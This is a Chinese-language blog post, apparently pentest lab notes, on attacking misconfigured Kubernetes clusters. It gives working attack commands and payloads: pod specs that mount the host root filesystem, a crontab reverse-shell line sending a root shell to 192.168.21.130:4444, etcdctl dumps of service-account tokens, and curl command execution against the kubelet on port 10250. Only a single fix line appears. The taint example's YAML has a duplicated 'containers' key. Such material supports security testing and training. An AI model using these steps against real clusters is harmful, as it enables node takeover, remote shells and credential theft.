---
title: K8s
date: 2026-12-09 23:05:00 +08:00
tags:
  - Kubernetes
  - 云原生安全
  - 未授权访问
categories:
  - 云原生安全
---

# K8s

## 简介

K8s主要是用来管理容器的一个平台，由三部分组成。

Master：管理节点

Nod：主机节点
Pod：容器节点

每个部分都存在不同的攻击面，大体如下所示：

![image](/img/k8s/image-20261209-230001.png)

一些常见开放端口

![image](/img/k8s/image-20261209-230002.png)

## K8s渗透

一些攻击点

![image](/img/k8s/image-20261209-230003.png)

环境

master：192.168.21.135

node1：192.168.21.133

node2：192.168.21.134

![image](/img/k8s/image-20261209-230004.png)

kubectl常用命令

```
# 查看所有的资源信息
kubectl get all
kubectl get --all-namespaces
# 获取pods列表
kubectl get pods -o wide --all-namespaces
-n 指定命令空间
-o wide 展示详细信息
# 执行命令
kubectl exec -it podsname -n namespace -- command
-- bash 进入 shell
# 下载文件
kubectl cp -n 命名空间 pod名字:/data/1.hprof(在pod中要下载文件的路径) (本地保存文件的路径)
```

### 0x01 API Server未授权访问（node）

Kubernetes 所有操作都会经过 API Server。在旧版本（小于1.16.0）会存在一个不安全的端口8080开启api server。新版本默认在/etc/kubernetes/manifests/kube-apiserver.yaml中已经关闭，可以手动配置开启。

添加下面的配置到/etc/kubernetes/manifests/kube-apiserver.yaml

```
- --insecure-port=8080
- --insecure-bind-address=0.0.0.0
```

![image](/img/k8s/image-20261209-230005.png)

重启kubectl服务，systemctl restart kubelet。未授权访问生效。

![image](/img/k8s/image-20261209-230006.png)

攻击：

利用kubectl工具可以直接连接：kubectl.exe -s 192.168.139.130:8080 get nodes

列出当前集群的主机和容器

![image](/img/k8s/image-20261209-230007.png)

创建一个pod，创建时候将node节点的 根目录挂载到容器的mnt目录

![image](/img/k8s/image-20261209-230008.png)

![image](/img/k8s/image-20261209-230009.png)

创建好以后，进入容器内部：kubectl -s 192.168.21.135:8080 --namespace=default exec -it xiaodi bash

添加一个计划任务，通过反弹shell形式获取node节点的控制权

```
echo -e "* * * * * root bash -i >& /dev/tcp/192.168.21.130/4444 0>&1\n" >> /mnt/etc/crontab
```

![image](/img/k8s/image-20261209-230010.png)

这里获取到node1的控制权。k8s在创建pod时候会根据pod的资源需求来分配用哪个node创建，该node不可控。

![image](/img/k8s/image-20261209-230011.png)

新版本默认不开启8080端口，但是如果配置不当，将anonymous用户配置进了管理员组，则6443端口同样存在未授权访问问题

未配置anonymous

![image](/img/k8s/image-20261209-230012.png)

kubectl create clusterrolebinding system:anonymous --clusterrole=cluster-admin --user=system:anonymous

![image](/img/k8s/image-20261209-230013.png)

kubectl --insecure-skip-tls-verify -s https://192.168.21.135:6443 get pods

账号密码随便输就行

![image](/img/k8s/image-20261209-230014.png)

修复：kubectl delete clusterrolebinding system:anonymous

攻击：

用发包工具向/api/v1/namespaces/default/pods/发送如下请求，创建一个恶意pod，同样将node的根目录挂载到容器里

![image](/img/k8s/image-20261209-230015.png)

```
{
  "apiVersion": "v1",
  "kind": "Pod",
  "metadata": {
    "annotations": {
      "kubectl.kubernetes.io/last-applied-configuration": "{\"apiVersion\":\"v1\",\"kind\":\"Pod\",\"metadata\":{\"annotations\":{},\"name\":\"test02\",\"namespace\":\"default\"},\"spec\":{\"containers\":[{\"image\":\"nginx:1.14.2\",\"name\":\"test02\",\"volumeMounts\":[{\"mountPath\":\"/host\",\"name\":\"host\"}]}],\"volumes\":[{\"hostPath\":{\"path\":\"/\",\"type\":\"Directory\"},\"name\":\"host\"}]}}\n"
    },
    "name": "test02",
    "namespace": "default"
  },
  "spec": {
    "containers": [
      {
        "image": "nginx:1.14.2",
        "name": "test02",
        "volumeMounts": [
          {
            "mountPath": "/host",
            "name": "host"
          }
        ]
      }
    ],
    "volumes": [
      {
        "hostPath": {
          "path": "/",
          "type": "Directory"
        },
        "name": "host"
      }
    ]
  }
}
```

![image](/img/k8s/image-20261209-230016.png)

然后就是进入容器写反弹shell

```
echo -e "* * * * * root bash -i >& /dev/tcp/192.168.21.130/4444 0>&1\n" >> /host/etc/crontab
```

![image](/img/k8s/image-20261209-230017.png)

### 0x02 etcd未授权（master）

类似于k8s的数据库，如果存在未授权访问的话可以尝试通过工具连接，获取保存的一些token信息，然后再用

token去连接6443管理服务器再通过创建恶意容器的形式获得node节点权限。

kubectl --insecure-skip-tls-verify -s https://192.168.21.135:6443 --token="token"

但是etcd节点默认配置开启了证书身份校验

![image](/img/k8s/image-20261209-230018.png)

访问2379端口的/version出现如下输出则可能存在未授权访问

![image](/img/k8s/image-20261209-230019.png)

同时etcd未授权利用有两个，分别是v2和v3版本

v2版本直接访问http://ip:2379/v2/keys/?recursive=true可以看到所有的key-value值（属于老版本较少遇到）

![image](/img/k8s/image-20261209-230020.png)

v3需要借助etcdctl来进行利用，连接时候必须添加insecure相关配置。

```
etcdctl.exe --insecure-transport=false --insecure-skip-tls-verify --endpoints=192.168.21.135:2379 get / --prefix
```

获取所有信息，这里内容非常多，一般重点看admin字眼相关的，可以快速提取包含secrets的路径，然后从返回的数据中挑选出一个具有高权限的 role 并读取其 token，这里以admin-user-token-fd7f4为例

![image](/img/k8s/image-20261209-230021.png)

确定路径后再进一步读取路径的内容，内容为token和一个证书

![image](/img/k8s/image-20261209-230022.png)

用此token即进行apiserver认证，通过创建恶意pod形式获取node控制权

![image](/img/k8s/image-20261209-230023.png)

![image](/img/k8s/image-20261209-230024.png)

![image](/img/k8s/image-20261209-230025.png)

### 0x03 kubelet未授权（pod）

10250 是 kubelet API 端口，用于管理 Node 上的 Pod。

如果配置不当，开启了anonymous认证，则可能存在未授权访问

未开启：

![image](/img/k8s/image-20261209-230026.png)

开启：这里134的node节点上配置

![image](/img/k8s/image-20261209-230027.png)

![image](/img/k8s/image-20261209-230028.png)

访问路由/runningpods获取正在运行的容器。

![image](/img/k8s/image-20261209-230029.png)

根据namespace、name、container来控制具体容器。

比如：default test03 test03

curl -X POST -k "https://192.168.139.132:10250/run/<namespace>/<pod>/<container>" -d "cmd=id"

![image](/img/k8s/image-20261209-230030.png)

控制的还是容器，所以后续还要想办法逃逸。

![image](/img/k8s/image-20261209-230031.png)

### 0x04 kube-proxy不安全配置（master）

因为k8s所有的控制指令都是通过api server来进行的，当运行以下命令

```
kubectl --insecure-skip-tls-verify proxy --accept-hosts=^.*$ --address=0.0.0.0 --port=8009
```

会在mater节点开启一个8009的代理端口，会将流量转发至6443。

如果该代理端口运行任何人访问，则存在未授权访问漏洞，利用与之前一样。

![image](/img/k8s/image-20261209-230032.png)

### 0x05 kubedashboard和config文件泄露

如果安装了k8s的dashboard服务，那么可以尝试访问，检测是否存在skip，如果存在配置不当则可以通过未授权访问的形式获取api server控制权

![image](/img/k8s/image-20261209-230033.png)

config文件泄露

如果存在k8sconfig文件泄露，则可以通过该config实现6443端口的认证。

![image](/img/k8s/image-20261209-230034.png)

### 0x06 污点横向&k8s攻击实际模拟

污点（Taint）与容忍（Toleration） 这一机制通常用于隔离敏感工作负载（例如，将数据库 Pod 限制到专用节点）。

kubectl describe node，查看节点上的标记。

存在NoSchedule为污点标志。

![image](/img/k8s/image-20261209-230035.png)

yaml配置

```
apiVersion: v1
kind: Pod
metadata:
  name: taint-test1
spec:
  nodeName: k8s-master  # 确保这里的名字与 kubectl get nodes 显示的一致
  tolerations:
  - key: "node-role.kubernetes.io/master"
    operator: "Exists"
    effect: "NoSchedule"
  containers:
  - image: nginx
    name: tainttest12
  containers:
  - name: tainttest12
    image: nginx
    volumeMounts:
    - mountPath: /mnt
      name: tainttest-volume
  volumes:
  - name: tainttest-volume
    hostPath:
      path: /
```

利用未授权创建pod

![image](/img/k8s/image-20261209-230036.png)
